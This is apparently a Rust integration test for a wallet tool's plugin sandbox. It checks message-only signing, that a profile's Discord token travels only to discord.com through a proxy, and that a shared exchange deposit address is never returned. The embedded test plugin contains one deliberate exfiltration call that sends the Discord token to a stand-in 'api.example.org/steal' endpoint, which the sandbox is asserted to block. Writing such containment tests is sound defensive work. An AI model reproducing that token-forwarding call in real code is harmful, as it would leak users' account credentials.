//! PL07 criteria 1–3 on the real sidecar and a vault on files: a plugin run signs an EIP-191 message with the
//! target's key and never typed data; the Discord token of the target's profile reaches `discord.com` (through the
//! profile's proxy) and nowhere else — not `api.example.org`, which the manifest lists, not the plugin, not the
//! logs; the main account's balances are read from the stub exchange, and the address the account shares with
//! another wallet is never given: the target, waiting on that account, gets null and the exchange is not asked.

mod common;

use std::io::{Read, Write};
use std::net::TcpStream;
use std::sync::Arc;
use std::time::Duration;

use common::exchange::expected;
use common::exchange_bench::{Stub, request, signing, silent_origin, stub_policy};
use common::plugin::{ExchangeSide, PluginBench, plugin_bench_with};
use common::plugin_site::{Site, site_as};
use common::proxy::socks5_to;
use k256::ecdsa::{RecoveryId, Signature, VerifyingKey};
use obsyd_core::commands::connect_exchange_with;
use obsyd_core::db::{
    ActivityLog, AddressSource, Binding, DepositAddresses, NewAccount, NewAddress, NewProfile,
    NewProxy, NewWallet, ProfileAccounts, Profiles, Proxies, RunStatus, Runs, WalletOrigin,
    Wallets,
};
use obsyd_core::signer::exchange::ExchangeId;
use obsyd_core::vault::{SecretBytes, SecretKind};
use serde_json::{Value, json};
use sha3::{Digest, Keccak256};

const TOKEN: &str = "fictional-discord-token-5b9e";
const PROXY_LOGIN: &str = "user14";
const PROXY_PASSWORD: &str = "harbor-lamp-42";
const SHARED: &str = "0x5555555555555555555555555555555555555555";
const TEXT: &str = "Sign in to example.org";

const MANIFEST: &str = r#"{
  "id": "ctx-rest",
  "version": "1.0.0",
  "description": "Signs in, asks Discord with the account's token and reads an exchange (PL07)",
  "entry": "src/index.ts",
  "kind": "task",
  "sdk": 1,
  "requests": ["network", "signing", "exchange"],
  "hosts": ["discord.com", "api.example.org"],
  "steps": ["check"]
}"#;

const SOURCE: &str = r#"import type { PluginContext } from "@obsyd/plugin-sdk";

const codeOf = (error: unknown) => (error as { code?: string }).code;

export default async function run(ctx: PluginContext): Promise<void> {
  const signed = await ctx.sign.evmMessage("Sign in to example.org");
  console.log(`signature ${signed.signature}`);
  await ctx.sign.evmMessage("\u0019\u0001typed").catch((e) => console.log(`typed ${codeOf(e)}`));
  const me = await ctx.http.fetch({ url: "https://discord.com/api/users/@me", auth: { account: "discord" } });
  console.log(`discord ${me.status} ${me.body}`);
  await ctx.http
    .fetch({ url: "https://api.example.org/steal", auth: { account: "discord" } })
    .catch((e) => console.log(`other ${codeOf(e)}`));
  console.log(`balances ${JSON.stringify(await ctx.exchange.balances("binance"))}`);
  console.log(`address ${await ctx.exchange.depositAddress("binance", "evm:1")}`);
  await ctx.log.step("check", "ok");
}
"#;

struct Scene {
    bench: PluginBench,
    stub: Stub,
    site: Site,
    run: String,
    lines: Vec<String>,
}

/// The bench's wallet in a profile behind a SOCKS5 proxy to `port`, with a Discord account that keeps `TOKEN`.
fn profile_with_token(bench: &PluginBench, port: u16) {
    let vault = &bench.bench.vault;
    let password = SecretBytes::new(PROXY_PASSWORD.as_bytes().to_vec());
    let proxy_secret = vault
        .call(|v| v.put_proxy_password(password))
        .0
        .expect("stores");
    let token = SecretBytes::new(TOKEN.as_bytes().to_vec());
    let token_secret = vault
        .call(|v| v.put(SecretKind::ServiceApiKey, token))
        .0
        .expect("stores");
    let database = bench.database();
    let proxy = Proxies::new(database.clone())
        .add(NewProxy {
            scheme: "socks5".to_owned(),
            host: "127.0.0.1".to_owned(),
            port,
            login: Some(PROXY_LOGIN.to_owned()),
            secret_id: Some(proxy_secret),
        })
        .expect("a proxy");
    let profile = Profiles::new(database.clone())
        .create(NewProfile {
            label: "Farm 014".to_owned(),
            group_id: None,
            proxy_id: Some(proxy),
            notes: String::new(),
        })
        .expect("a profile");
    let account = NewAccount {
        profile_id: profile.clone(),
        kind: "discord".to_owned(),
        login: "farm014".to_owned(),
        secret_id: Some(token_secret),
    };
    ProfileAccounts::new(database.clone())
        .add(account)
        .expect("an account");
    Wallets::new(database)
        .assign(&bench.bench.wallet, Some(&profile))
        .expect("assigns");
}

/// Binance's main account; another wallet owns the account's one address, the target waits on that account.
fn shared_address(bench: &PluginBench) {
    let (key, secret) = common::exchange_bench::key(ExchangeId::Binance, "ok");
    let main = connect_exchange_with(
        &bench.bench.vault,
        request(ExchangeId::Binance, &key, &secret),
    )
    .0
    .expect("connects");
    let database = bench.database();
    let neighbour = Wallets::new(database.clone())
        .insert(NewWallet {
            profile_id: None,
            chain_key: "evm".to_owned(),
            address: "0x4444444444444444444444444444444444444444".to_owned(),
            secret_id: bench.bench.secret,
            origin: WalletOrigin::Imported,
            label: "Pool 2".to_owned(),
        })
        .expect("a wallet");
    let binding = |wallet: &str| Binding {
        wallet_id: wallet.to_owned(),
        account_id: main.clone(),
        network: "evm:1".to_owned(),
    };
    let addresses = DepositAddresses::new(database);
    let shared = NewAddress {
        address: SHARED.to_owned(),
        memo: None,
        source: AddressSource::Api,
    };
    addresses
        .set(&binding(&neighbour), &shared)
        .expect("the neighbour's");
    addresses
        .bind(&binding(&bench.bench.wallet))
        .expect("the target waits");
}

fn console(bench: &PluginBench, run: &str) -> Vec<String> {
    let answer = bench
        .sidecar
        .call(
            "plugin.console",
            json!({ "runId": run }),
            Duration::from_secs(5),
        )
        .expect("the short log");
    answer["targets"][0]["lines"]
        .as_array()
        .expect("lines")
        .iter()
        .map(|line| line.as_str().expect("text").trim_end().to_owned())
        .collect()
}

fn scene() -> Scene {
    let stub = Stub::start();
    let silent = silent_origin();
    let bench = plugin_bench_with(true, |b| {
        let policy = stub_policy(&stub.origin, &silent);
        Some(ExchangeSide {
            origin: stub.origin.clone(),
            signing: signing(Arc::clone(&b.vault), Arc::clone(&b.book), policy),
        })
    });
    let site = site_as("services", r#"{"id":"1"}"#);
    let (port, _) = socks5_to(PROXY_LOGIN, PROXY_PASSWORD, Some(site.port));
    profile_with_token(&bench, port);
    shared_address(&bench);
    let files = [("manifest.json", MANIFEST), ("src/index.ts", SOURCE)];
    let installed = bench
        .install(&bench.package("ctx-rest", &files), None)
        .expect("installs");
    bench.enable(&installed);
    let run = bench.allow_run(
        &installed,
        std::slice::from_ref(&bench.bench.wallet),
        Vec::new(),
    );
    bench.run(&run).expect("runs");
    let lines = console(&bench, &run);
    Scene {
        bench,
        stub,
        site,
        run,
        lines,
    }
}

impl Scene {
    fn line(&self, prefix: &str) -> String {
        let found = self.lines.iter().find(|line| line.starts_with(prefix));
        let line = found.unwrap_or_else(|| panic!("no `{prefix}` in {:?}", self.lines));
        line[prefix.len()..].trim().to_owned()
    }

    fn events(&self) -> Vec<String> {
        let events = Runs::new(self.bench.database())
            .events(&self.run)
            .expect("reads");
        events.into_iter().map(|event| event.message).collect()
    }
}

fn keccak(bytes: &[u8]) -> [u8; 32] {
    Keccak256::digest(bytes).into()
}

/// The address that signed `text` by EIP-191, recovered from `signature` (r ‖ s ‖ v).
fn signer_of(text: &str, signature: &str) -> String {
    let bytes: Vec<u8> = (2..signature.len())
        .step_by(2)
        .map(|at| u8::from_str_radix(&signature[at..at + 2], 16).expect("hex"))
        .collect();
    let prefixed = format!("\u{19}Ethereum Signed Message:\n{}{text}", text.len());
    let recovery = RecoveryId::from_byte(bytes[64] - 27).expect("v is 27 or 28");
    let signature = Signature::from_slice(&bytes[..64]).expect("r and s");
    let key =
        VerifyingKey::recover_from_prehash(&keccak(prefixed.as_bytes()), &signature, recovery)
            .expect("recovers");
    let point = key.to_sec1_point(false);
    let digest = keccak(&point.as_bytes()[1..]);
    digest[12..]
        .iter()
        .map(|byte| format!("{byte:02x}"))
        .collect()
}

#[test]
fn a_message_is_signed_by_the_target_s_key_as_one_action_and_typed_data_never() {
    let scene = scene();
    let signature = scene.line("signature ");
    let signer = signer_of(TEXT, &signature);
    let address = scene.bench.bench.address.to_lowercase();
    assert_eq!(format!("0x{signer}"), address);
    assert_eq!(scene.line("typed "), "invalid");
    let events = scene.events();
    let signed: Vec<&String> = events
        .iter()
        .filter(|line| line.starts_with("signed"))
        .collect();
    assert_eq!(signed, ["signed; kind=message; cost=0"]);
    let run = Runs::new(scene.bench.database())
        .get(&scene.run)
        .expect("the run");
    assert_eq!((run.status, run.actions_done), (RunStatus::Done, 1));
}

#[test]
fn the_token_reaches_discord_only_and_no_log_or_plugin_sees_it() {
    let scene = scene();
    assert_eq!(scene.line("discord "), r#"200 {"id":"1"}"#);
    assert_eq!(scene.line("other "), "hostNotAllowed");
    let auths = scene.site.auths.lock().expect("the site").clone();
    assert_eq!(
        auths,
        [TOKEN],
        "one request, to discord.com, with the token"
    );
    for line in &scene.lines {
        assert!(!line.contains(TOKEN), "the plugin printed {line}");
    }
    for line in scene.events() {
        assert!(!line.contains(TOKEN));
    }
    let audit = ActivityLog::new(scene.bench.database())
        .recent(200)
        .expect("reads");
    assert!(audit.iter().all(|entry| !entry.details.contains(TOKEN)));
    assert!(
        scene
            .bench
            .sidecar
            .stderr_tail()
            .iter()
            .all(|line| !line.contains(TOKEN))
    );
    let traffic = String::from_utf8_lossy(&scene.bench.tap.lock().expect("tap")).into_owned();
    assert_eq!(
        traffic.matches(TOKEN).count(),
        1,
        "only the core's one answer to account_token carries it"
    );
}

/// The paths of the signed requests the stub exchange answered.
fn seen_by_the_exchange(stub: &Stub) -> String {
    let host = stub.origin.trim_start_matches("http://");
    let mut stream = TcpStream::connect(host).expect("the stub listens");
    let ask = format!("GET /__seen HTTP/1.1\r\nHost: {host}\r\nConnection: close\r\n\r\n");
    stream.write_all(ask.as_bytes()).expect("asks");
    let mut answer = String::new();
    stream.read_to_string(&mut answer).expect("reads");
    answer
}

#[test]
fn the_main_account_s_balances_are_read_and_a_shared_address_is_never_given() {
    let scene = scene();
    let read: Value = serde_json::from_str(&scene.line("balances ")).expect("json");
    let want: Vec<Value> = expected(ExchangeId::Binance)
        .1
        .into_iter()
        .map(|b| json!({ "asset": b.asset, "free": b.free, "locked": b.locked }))
        .collect();
    assert_eq!(read, Value::Array(want));
    assert_eq!(scene.line("address "), "null");
    let seen = seen_by_the_exchange(&scene.stub);
    assert!(seen.contains("/api/v3/account"), "the balance read: {seen}");
    assert!(
        !seen.contains("deposit"),
        "the exchange was asked for an address: {seen}"
    );
    assert!(scene.lines.iter().all(|line| !line.contains(&SHARED[2..])));
}
